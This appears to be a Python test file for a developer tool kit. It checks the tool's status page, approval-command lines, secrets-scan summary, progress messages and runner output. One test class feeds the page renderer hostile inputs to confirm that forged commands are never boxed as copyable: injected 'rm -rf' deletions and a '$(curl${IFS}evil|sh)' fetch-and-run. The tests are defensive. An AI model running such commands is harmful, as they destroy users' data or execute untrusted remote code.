"""The third walk on a large private copy: what the status page and the look tell a design partner. Each rule has a
test here; the command in a box is tested in test_w17_page_issue."""

import copy
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import _paths  # noqa: F401  (puts scripts/ on the import path)

from chatstart import lookscan
from reporting import pagerender, pagesays

from fake import CFG
from sfk import common, hidden, page, queue

FOUND = ['config/a%d.env' % i for i in range(9)]


class ThePlanThatWaits(unittest.TestCase):
    def test_a_plan_in_its_open_pull_request_is_not_called_unwritten(self):
        said = pagesays.plan_waits('The plan is not written yet', [{'plan_pr_n': 12}])
        self.assertIn('pull request #12', said)
        self.assertNotIn('not written', said)
        self.assertEqual(pagesays.plan_waits('blank', [{}]), 'blank')  # no such pull request: as it was
        self.assertEqual(pagesays.plan_waits('', [{'plan_pr_n': 12}]), '')  # and nothing said when the plan is written

    def test_the_machine_says_the_plan_waits_in_its_pull_request_not_that_main_has_problems(self):
        gh = SimpleNamespace(open_prs=lambda: [{'number': 31, 'head': {'ref': 'task/t-4.p'}}])
        out = []
        with (
            mock.patch.object(queue, 'sort_out', return_value=([], {}, ['a task has no paths'])),
            mock.patch('adoption.cutover.in_progress', return_value=''),
        ):
            queue._run(Path('.'), {'main': 'main'}, gh, out.append)
        self.assertIn('pull request #31', out[0])
        self.assertNotIn('has 1 problem', out[0])
        gh = SimpleNamespace(open_prs=lambda: [])
        with (
            mock.patch.object(queue, 'sort_out', return_value=([], {}, ['a task has no paths'])),
            mock.patch('adoption.cutover.in_progress', return_value=''),
        ):
            queue._run(Path('.'), {'main': 'main'}, gh, out.append)
        self.assertIn('The plan on main has 1 problem', out[1])


class AWarningThatNamesNothing(unittest.TestCase):
    def test_it_does_not_say_open_what_it_names(self):
        self.assertNotIn('Open what it names', page.looked_at('the runner is quiet'))
        self.assertIn('factory doctor', page.looked_at('the runner is quiet'))
        self.assertIn('Open what it names', page.looked_at('the file `a/b.py` has a problem'))


class TheSecretsListSaysHowMuchWasRead(unittest.TestCase):
    def test_five_names_a_count_and_how_much_was_read(self):
        lk = SimpleNamespace(found=FOUND, read=300, total=1000, unread=lambda: [1], unopened=[], stopped=0)
        with (
            mock.patch.object(lookscan, 'look', return_value=lk),
            mock.patch.object(lookscan, 'said', return_value='x'),
        ):
            kept = lookscan.tracked_said(Path('.'), {})
        line = next(x for x in kept if 'look like secrets' in x)
        self.assertIn('300 of 1000', line)
        self.assertIn('config/ (9 files)', line)  # nine of one folder: the folder, once, with its count
        self.assertNotIn('config/a5.env', line)
        self.assertIn('rotated', line)


class TheListOfFilesNotRunIsShort(unittest.TestCase):
    def test_the_end_of_set_up_shows_five_and_counts_the_rest(self):
        from onboarding import setup

        lines = ['f%d.sh is not run by an agent' % i for i in range(30)]
        out = []
        with (
            mock.patch.object(setup.hookprobe, 'scripts_report', return_value=('', lines, [])),
            mock.patch.object(setup.hookprobe, 'problem', return_value=''),
        ):
            setup.check_setup(copy.deepcopy(CFG), out.append, Path(tempfile.mkdtemp()), short=True)
        shown = [x for x in out if 'is not run by an agent' in x]
        self.assertEqual(len(shown), 5, out)
        self.assertTrue(any('and 25 more' in x for x in out), out)


class TheReviewerLineIsOnThePage(unittest.TestCase):
    def test_the_arrangement_is_said(self):
        cfg = {'accounts': {'reviewer2': 'r2'}}
        self.assertIn('two reviewer accounts', pagesays.reviewer_rule(cfg))


class TheLookAfterSetUp(unittest.TestCase):
    def repo(self):
        import os
        import subprocess

        tmp = Path(tempfile.mkdtemp())
        env = {
            **os.environ,
            'GIT_AUTHOR_NAME': 'x',
            'GIT_AUTHOR_EMAIL': 'x@x',
            'GIT_COMMITTER_NAME': 'x',
            'GIT_COMMITTER_EMAIL': 'x@x',
        }

        def git(*a):
            subprocess.run(['git', '-C', str(tmp), *a], check=True, capture_output=True, env=env)

        git('init', '-q')
        (tmp / '.factory').mkdir()
        (tmp / '.factory' / 'config.json').write_text('{"lander": "factory", "kit_setup": "x"}')
        git('add', '-A'), git('commit', '-qm', 'set-up')
        return tmp, git

    def gather(self, tmp, current=True):
        from freshstart import deploysigns, look

        with (
            mock.patch.object(look.older, 'stamped', return_value=current),
            mock.patch.object(deploysigns, 'signs', return_value=[]) as scan,
        ):
            facts, sources, _ = look.gather(tmp)
        return scan.called, facts['deploy_sign'], sources['deploy_sign']

    def test_nothing_changed_since_set_up_is_not_read_again_and_is_never_said_no(self):
        tmp, _ = self.repo()
        called, fact, source = self.gather(tmp)
        self.assertFalse(called)
        self.assertIsNone(fact)  # not sure, never "no"
        self.assertIn('not sure', source)

    def test_a_workflow_added_after_set_up_is_read(self):
        tmp, git = self.repo()
        (tmp / '.github' / 'workflows').mkdir(parents=True)
        (tmp / '.github' / 'workflows' / 'ship.yml').write_text('environment: production\n')
        self.assertTrue(self.gather(tmp)[0])  # not yet committed: the folder differs
        git('add', '-A'), git('commit', '-qm', 'ship')
        self.assertTrue(self.gather(tmp)[0])  # committed: the tree differs from set-up's

    def test_an_older_install_is_always_read(self):
        tmp, _ = self.repo()
        self.assertTrue(self.gather(tmp, current=False)[0])


class TheReviewerLineAndTheEarlierPresses(unittest.TestCase):
    def test_the_page_says_who_looks_at_a_risky_card(self):
        from test_w17_page_issue import OneStory

        story = OneStory()
        body, _ = story.compute()
        self.assertIn('Risky cards', body)


class AStaleNoneForMustKeep(unittest.TestCase):
    def test_a_command_given_after_the_record_was_written_is_not_called_missing(self):
        found = {'checks': [{'check': 'must_keep', 'class': 'none'}]}
        self.assertIn('must_keep has no command', pagesays.check_lines(found)[0][0])
        self.assertEqual(pagesays.check_lines(found, {'must_keep_cmd': 'make keep'})[0], [])


class HiddenSaysWhatToDo(unittest.TestCase):
    def test_a_missing_folder_setting_names_the_next_step(self):
        with self.assertRaises(common.FactoryError) as e:
            hidden.make_folder(Path('.'), {})
        self.assertIn('factory hidden init', str(e.exception))
        with self.assertRaises(common.FactoryError) as e:
            hidden.sync(Path('.'), {})
        self.assertIn('factory hidden sync', str(e.exception))


class TheBoxedCommand(unittest.TestCase):
    def test_the_command_is_plain_text_in_its_own_box_and_no_backtick_is_left_in_the_sentence(self):
        line = 'python3 $KIT/scripts/factory.py approve-local --item a --version v --value approve'
        said = pagerender.with_box('- ', 'Run `%s` to go on.' % line, 400, [])
        self.assertIn('\n```\n%s\n```' % line, said)
        self.assertNotIn('`factory', said.split('\n')[0])


if __name__ == '__main__':
    unittest.main()


class EveryApproveLineIsOneThatIsAccepted(unittest.TestCase):
    def values(self, text):
        import re

        return re.findall(r'approve-local --item \S+ --version \S+ --value (\w+)', text)

    def test_the_line_set_up_and_comeback_print_names_a_value_the_store_takes(self):
        from chatstart import handoff

        said = handoff.approval_path('practice', {})
        got = self.values(said)
        self.assertTrue(got, said)
        for v in got:
            self.assertIn(v, common.RECORD_VALUES)

    def test_the_page_and_the_hand_over_make_the_line_in_one_place(self):
        from management import pagewords

        line = pagewords.approve_command('7', 'abc', 'approve')
        self.assertEqual(self.values(line), ['approve'])
        for p in ('scripts/chatstart/handoff.py', 'scripts/management/pagewords.py'):
            text = (Path(__file__).resolve().parent.parent / p).read_text()
            self.assertEqual(text.count('factory.py approve-local'), 1 if 'pagewords' in p else 0, p)

    def test_the_documents_name_only_values_the_store_takes(self):
        root = Path(__file__).resolve().parent.parent
        for f in [*(root / 'docs').glob('*.md'), *(root / 'skills').rglob('*.md')]:
            for v in self.values(f.read_text()):
                self.assertIn(v, common.RECORD_VALUES, f.name)


class TheCardsSectionIsNeverEmpty(unittest.TestCase):
    def test_after_a_card_landed_it_says_so_and_with_a_card_open_it_lists_it(self):
        row = {'n': 5, 'title': 't', 'stage': 'done', 'owner': False, 'blocker': '', 'risky': False}
        body = pagerender.render('a' * 12, [row], 1, 1, 'tasks', roadblocks=[], fresh=[], product=0, asks=[])
        cards = body.split('## Cards')[1].split('\n## ')[0]
        self.assertIn('no card is open now; 1 landed', cards)
        body = pagerender.render('a' * 12, [], 0, 0, 'tasks', roadblocks=[], fresh=[], product=0, asks=[])
        self.assertIn('no card is open now', body)
        self.assertNotIn('landed', body.split('## Cards')[1].split('\n## ')[0])


class TheMergeJobLandsAfterTheCutOver(unittest.TestCase):
    def test_while_observing_the_note_says_when_it_lands(self):
        from fake import CFG
        from sfk import flow

        pr = {'number': 5, 'head': 'a' * 40}
        for adoption, after in (('observe', True), ('enforce', False)):
            cfg = dict(copy.deepcopy(CFG), merge_mode='job', adoption=adoption)
            said = flow.merge_wait(pr, cfg, 'review')['note']
            self.assertIn('the merge job lands PR #5', said)
            self.assertEqual('once the cut-over is done' in said, after, said)


class TheLineToTypeIsPrintedOnce(unittest.TestCase):
    def test_a_plan_card_has_its_line_in_the_plan_section_only(self):
        line = 'Type `python3 $KIT/scripts/factory.py approve-local --item card/5 --version v1 --value approve`.'
        row = {'n': 5, 'title': 'Plan', 'stage': 'human', 'owner': True, 'blocker': 'waits', 'risky': False}
        row.update(press=line, screen=[('What changes', ['a'])], plan_items=[{'sentence': line, 'version': 'v1'}])
        body = pagerender.render('a' * 12, [row], 1, 2, 'tasks', roadblocks=[], fresh=[], product=0, asks=[])
        self.assertEqual(body.count('approve-local --item card/5'), 1, body)
        row.pop('plan_items'), row.pop('screen')  # a plain card: its line is under it, once
        body = pagerender.render('a' * 12, [row], 1, 2, 'tasks', roadblocks=[], fresh=[], product=0, asks=[])
        self.assertEqual(body.count('approve-local --item card/5'), 1, body)


class AQueueRunThatOpensNothingSaysWhy(unittest.TestCase):
    def run_with(self, items):
        from adoption import adopt
        from pace import choice

        cfg = dict(copy.deepcopy(CFG), owner_items_max=9, landed_unshown_max=9)
        out = []
        with (
            mock.patch('adoption.cutover.in_progress', return_value=''),
            mock.patch.object(queue, 'sort_out', return_value=(items, {}, [])),
            mock.patch.object(adopt, 'landed', return_value=set()),
            mock.patch.object(queue, 'opened', return_value={t['key']: {'number': 1, 'state': 'open'} for t in items}),
            mock.patch.object(queue, 'recent', return_value={}),
            mock.patch.object(page, 'cards', return_value=[]),
            mock.patch.object(page, 'owner_load', return_value=0),
            mock.patch.object(choice, 'asked', return_value=0),
        ):
            queue._run(Path('.'), cfg, SimpleNamespace(), out.append)
        return out

    def test_no_task_and_every_task_already_open_each_say_so(self):
        self.assertIn('holds no task', self.run_with([])[0])
        self.assertIn('already has its card', self.run_with([{'id': 'a', 'key': 'w/a', 'title': 't'}])[0])


class AfterAWaveLandedTheNextStepIsNotTheFirstWave(unittest.TestCase):
    def test_comeback_says_next_not_first(self):
        import subprocess

        from chatstart import handoff

        from sfk import tasks

        tmp = Path(tempfile.mkdtemp())
        env = dict(GIT_AUTHOR_NAME='x', GIT_AUTHOR_EMAIL='x@x', GIT_COMMITTER_NAME='x', GIT_COMMITTER_EMAIL='x@x')

        def git(*a):
            subprocess.run(
                ['git', '-C', str(tmp), *a], check=True, capture_output=True, env={**__import__('os').environ, **env}
            )

        git('init', '-q')
        (tmp / '.factory').mkdir()
        (tmp / '.factory' / 'config.json').write_text('{}')
        git('add', '-A'), git('commit', '-qm', 'one')
        self.assertIn('approve the first wave', handoff.next_step(tmp))
        d = tmp / tasks.TASKS_DIR / 'w1' / 't1'
        d.mkdir(parents=True)
        (d / 'task.json').write_text('{}')
        git('add', '-A'), git('commit', '-qm', 'two')
        self.assertNotIn('first wave', handoff.next_step(tmp))


class TheRunnerNamesAReleasedCardOnce(unittest.TestCase):
    def test_the_line_has_one_number(self):
        from adoption import adopt
        from management import controls
        from pace import choice

        from sfk import circle, controlled, decisions, flow, halts, runner

        issue = {'number': 501, 'labels': []}
        gh = mock.MagicMock()
        gh.login.return_value = 'me'
        gh.comments.return_value = []
        cfg = dict(copy.deepcopy(CFG), parallel=1)
        with (
            mock.patch.object(controls, 'takeover_at', return_value=''),
            mock.patch.object(halts, 'hold', return_value=''),
            mock.patch.object(runner, 'halted', return_value=''),
            mock.patch.object(runner, 'start_blocks', return_value=''),
            mock.patch.object(adopt, 'cards', return_value=[issue]),
            mock.patch.object(runner, 'all_holds', return_value={}),
            mock.patch.object(controls, 'in_force', return_value={}),
            mock.patch.object(controlled, 'order', side_effect=lambda held, issues: issues),
            mock.patch.object(circle, 'held', return_value=set()),
            mock.patch.object(choice, 'asked', return_value=0),
            mock.patch.object(flow, 'dead_run', return_value=''),
            mock.patch.object(flow, 'read_state', return_value=([], {})),
            mock.patch.object(flow, 'stage_of', return_value='human'),
            mock.patch.object(decisions, 'chosen', return_value='retry'),
            mock.patch.object(runner, 'release', return_value='#501 released, back to build'),
            mock.patch.object(runner, 'manifest_reader', return_value=None),
        ):
            got = runner._tick(gh, cfg, Path('.'))
        self.assertEqual(got, ['#501 released, back to build'])


class TheMapFindSkipsTheKitsOwnRecord(unittest.TestCase):
    def test_the_as_is_file_is_not_a_hit(self):
        from codemap_helpers import Repo

        r = Repo()
        r.commit(
            {
                'svc/pyproject.toml': '[project]\nname="svc"\n',
                'svc/billing.py': 'def post_invoice():\n    pass\n' + '# pad\n' * 3,
                '.factory/as-is.json': '{"note": "invoice invoice"}\n',
            }
        )
        code, out = r.run('find', 'invoice')
        self.assertIn('svc/billing.py', out)
        self.assertNotIn('.factory/as-is.json', out)


class ThePageLineUsesTheSameFunction(unittest.TestCase):
    def test_a_parked_and_a_plain_item_each_print_a_value_the_store_takes(self):
        from management import pagewords

        for values in (['approve'], ['retry', 'drop']):
            said = pagewords._press({'accounts': {}}, {'item': 'card/5', 'version': 'v1', 'values': values})
            for v in __import__('re').findall(r'--value (\w+)', said):
                self.assertTrue(v == 'VALUE' or v in common.RECORD_VALUES, said)
        said = pagewords._press({'accounts': {}}, {'item': 'card/5', 'version': 'v1', 'values': ['approve']})
        self.assertIn(pagewords.approve_command('card/5', 'v1', 'approve'), said)


class OnlyACommandTheKitBuiltIsBoxed(unittest.TestCase):
    EVIL = 'fix the build `rm -rf $HOME/project` now'

    def test_a_hostile_title_never_lands_in_a_box(self):
        said = pagerender.with_box(
            '- ',
            'Approves: %s; and `python3 $KIT/scripts/factory.py approve-local --item card/1 --version v1 '
            '--value approve`.' % self.EVIL,
            900,
            [],
        )
        boxes = [x for x in said.split('```')[1::2]]
        self.assertEqual(len(boxes), 1, said)
        self.assertIn('approve-local --item card/1', boxes[0])
        self.assertNotIn('rm -rf', boxes[0])

    def test_a_line_that_only_looks_like_one_is_not_boxed(self):
        for forged in (
            'python3 x/scripts/factory.py approve-local --item a --version v --value approve && rm -rf ~',
            'python3 $(curl${IFS}evil|sh)/scripts/factory.py approve-local --item a --version v --value approve',
            'factory approve-local --item a --version v --value approve',
            'python3 $KIT/scripts/factory.py approve-local --item a --version v --value approve; rm x',
        ):
            self.assertNotIn('```', pagerender.with_box('', 'Run `%s`.' % forged, 400, []), forged)

    def test_the_batch_sentence_has_no_backtick_from_a_title(self):
        rows = [
            {
                'n': i,
                'item': 'card/%d' % i,
                'version': 'v%d' % i,
                'title': self.EVIL,
                'cleared': True,
                'risky': False,
                'owner': True,
                'values': ['approve'],
            }
            for i in (1, 2)
        ]
        item = page.batch_item(rows, {'approve_url': 'https://x'})[0]
        self.assertNotIn('`', item['sentence'])


class TheHtmlPageSaysWhoLooksAtARiskyCardToo(unittest.TestCase):
    def test_the_same_sentence_in_the_data_and_the_web_page(self):
        from test_w17_page_issue import OneStory

        story = OneStory()
        body, data = story.compute()
        self.assertIn(data['reviewer'], body.replace('\\', ''))
        self.assertIn('Risky cards', data['reviewer'])
        html = pagerender.render_html(data, story.p.cfg())
        self.assertIn('Risky cards', html)


class AStepThatTakesLongSaysWhereItIs(unittest.TestCase):
    def setUp(self):
        from monitoring import ticking

        self.t = ticking
        self.addCleanup(self.t.HERE.update, say=None, n='')

    def test_a_long_step_says_a_line_every_so_often_with_the_change_and_the_seconds(self):
        import time

        said = []
        self.t.HERE.update(say=said.append, n=7)
        with self.t.ticking('copying the project to grade {change}', every=0.05):
            end = time.time() + 10  # until it has said two lines: a busy machine (a hosted Mac) runs the ticker late
            while len(said) < 2 and time.time() < end:
                time.sleep(0.02)
        self.assertGreaterEqual(len(said), 2, said)
        self.assertRegex(said[0], r'^copying the project to grade change #7 \(\d+ s\)$')

    def test_a_quick_step_and_a_pass_with_no_voice_say_nothing(self):
        said = []
        self.t.HERE.update(say=said.append, n=7)
        with self.t.ticking('x {change}', every=5):
            pass
        self.assertEqual(said, [])
        self.t.HERE.update(say=None)
        with self.t.ticking('x', every=0.01):
            pass

    def test_a_copy_says_how_many_of_how_many_files(self):
        import time

        said = []
        tmp = Path(tempfile.mkdtemp())
        for i in range(3):
            (tmp / ('f%d' % i)).write_text('x')
        self.t.HERE.update(say=said.append, n=2)
        with self.t.ticking('copying {change}', tmp, 10, every=0.05):
            time.sleep(0.12)
        self.assertIn('3 of 10 files', said[0])

    def test_the_merge_job_asks_for_a_line_while_it_copies_and_while_it_runs_the_checks(self):
        from sfk import mergejob

        wanted = []

        class Seen:
            def __init__(self, what, *a, **k):
                wanted.append(what)

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

        cfg = dict(copy.deepcopy(CFG), _wrapper=[])
        with mock.patch.object(mergejob, 'ticking', Seen):
            mergejob.run_cmd('true', Path(tempfile.mkdtemp()), cfg, [])
        self.assertTrue(any('running the checks' in w for w in wanted), wanted)
        import inspect

        self.assertIn("ticking('copying the project to grade {change}'", inspect.getsource(mergejob.composed))


class TheMachineCommandSaysEachLineAsItComes(unittest.TestCase):
    def test_its_output_is_line_buffered_and_a_plain_buffer_is_left_alone(self):
        import io
        import sys
        from types import SimpleNamespace

        from commandline import dispatch

        from sfk import adapters, mergejob

        class Out(io.StringIO):
            asked = None

            def reconfigure(self, **kw):
                Out.asked = kw

        args = SimpleNamespace(cmd='machine', loop=False)
        for out, expect in ((Out(), {'line_buffering': True}), (io.StringIO(), None)):
            Out.asked = None
            with (
                mock.patch.object(sys, 'stdout', out),
                mock.patch.object(mergejob, 'machine_once', return_value=[]),
                mock.patch.object(adapters, 'guard', mock.MagicMock()),
            ):
                dispatch.run(args, Path('.'), {}, lambda c: c, lambda c: None, lambda c, d: None)
            self.assertEqual(Out.asked, expect)


class ATypedAnswerIsNotAPressThatWasNotUsed(unittest.TestCase):
    def test_the_runners_output_is_line_buffered_too(self):
        """`run` said its first line only when it ended, when its output went to a pipe (a chat, a log): the walk saw
        no line for over thirty seconds on a busy machine while the runner had said two."""
        import io
        import sys
        from types import SimpleNamespace

        from commandline import dispatch

        from sfk import runner

        class Out(io.StringIO):
            asked = None

            def reconfigure(self, **kw):
                Out.asked = kw

        args = SimpleNamespace(cmd='run', once=True, card=None)
        cfg = {'runner_interval_seconds': 300}
        for out, expect in ((Out(), {'line_buffering': True}), (io.StringIO(), None)):
            Out.asked = None
            with (
                mock.patch.object(sys, 'stdout', out),
                mock.patch.object(runner, 'ci_refused', return_value=''),
                mock.patch.object(runner, 'loop', return_value=None),
            ):
                dispatch.run(args, Path('.'), cfg, lambda c: c, lambda c: None, lambda c, d: None)
            self.assertEqual(Out.asked, expect)

    def test_a_names_yes_and_an_order_are_not_listed_as_unused_but_a_press_on_a_card_is(self):
        from sfk import approvals, decisions

        of = {
            'a.json': ('settings/deploy-answer', 'approve'),
            'b.json': ('control/team', 'pause'),
            'c.json': ('settings/fresh-yes-3', 'approve'),
            'd.json': ('card/5', 'approve'),
        }
        bad = [(n, 'it names a version that is not the one on the page') for n in of]
        with (
            mock.patch.object(approvals, 'open_store', return_value=(object(), None)),
            mock.patch.object(approvals, 'read', return_value=([], bad)),
            mock.patch.object(
                decisions, 'press_of', side_effect=lambda cfg, root, name, held=False: () if held else of[name]
            ),
        ):
            got = decisions.refused({}, Path('.'), {})
        self.assertEqual([n for n, _ in got], ['d.json'])


class AMissedPlantedFaultSaysWhatToDo(unittest.TestCase):
    def test_the_note_says_what_it_means_and_the_two_ways_out(self):
        from hiddenproof import proof

        with mock.patch.object(proof, '_record', return_value={'1': {'caught': False, 'fault': 'a.py'}}):
            (note,) = proof.notes(Path('.'))
        self.assertIn('the gate did not catch a planted fault (wave 1: a.py)', note)
        self.assertIn('Add tests that fail when that code is broken', note)
        self.assertIn('factory setup', note)
        self.assertGreaterEqual(len(note.split('. ')), 3)


class TheStatusTellsTheRowsTruly(unittest.TestCase):
    def test_the_terminal_does_not_say_one_approve_line_twice(self):
        from management import waiting

        line = (
            'type `python3 $KIT/scripts/factory.py approve-local --item card/5 --version v1abcdefghijk --value approve`'
        )
        data = {'waiting': [{'item': 'card/5', 'title': 'Spec', 'sentence': line}], 'cards': [{'n': 5, 'press': line}]}
        with mock.patch.object(waiting.page, 'compute', return_value=('', data)):
            out = waiting.lines(None, {}, Path('.'))
        self.assertEqual(sum('approve-local --item card/5' in x for x in out), 1, out)
        data['waiting'] = []
        with mock.patch.object(waiting.page, 'compute', return_value=('', data)):
            out = waiting.lines(None, {}, Path('.'))
        self.assertEqual(sum('approve-local --item card/5' in x for x in out), 1, out)  # a card alone is still there

    def test_an_open_spec_pull_request_shows_in_the_pr_column_and_a_checker_approval_in_reviews(self):
        from reporting import health

        facts = {
            'stage': 'spec',
            'pr': None,
            'spec_pr': {'number': 9, 'state': 'open'},
            'plan_pr': None,
            'checks': 'pass',
            'reviews': {},
            'check_reviews': {'checker': 'approved'},
            'state': {},
        }
        gh = mock.MagicMock()
        gh.login.return_value = 'me'
        gh.issues.return_value = [{'number': 5}]
        with (
            mock.patch.object(health.flow, 'facts', return_value=facts),
            mock.patch.object(health.flow, 'decide', return_value={'note': '', 'run': ''}),
            mock.patch.object(health.flow, 'recut_answer', return_value=''),
            mock.patch.object(health.flow, 'waiting_text', return_value=''),
        ):
            rows = health.status(gh, {'label': 'x'}, lambda *_: None)
        self.assertEqual(rows[0][2], '#9')
        self.assertIn('check checker:approved', rows[0][4])


class ApproveLocalSaysWhatItRecorded(unittest.TestCase):
    def test_the_answer_is_in_words_with_the_item_and_the_value(self):
        import io
        from contextlib import redirect_stdout
        from types import SimpleNamespace

        from commandline import dispatch

        from sfk import approvals

        a = SimpleNamespace(cmd='approve-local', item='card/5', version='v', value='approve', who='')
        out = io.StringIO()
        with mock.patch.object(approvals, 'write_local', return_value='abc123.json'), redirect_stdout(out):
            dispatch.run(a, Path('.'), {}, lambda c: c, lambda c: None, lambda c, d: None)
        said = out.getvalue()
        self.assertIn('Recorded: your "approve" on card/5', said)
        self.assertNotIn('written: ', said)
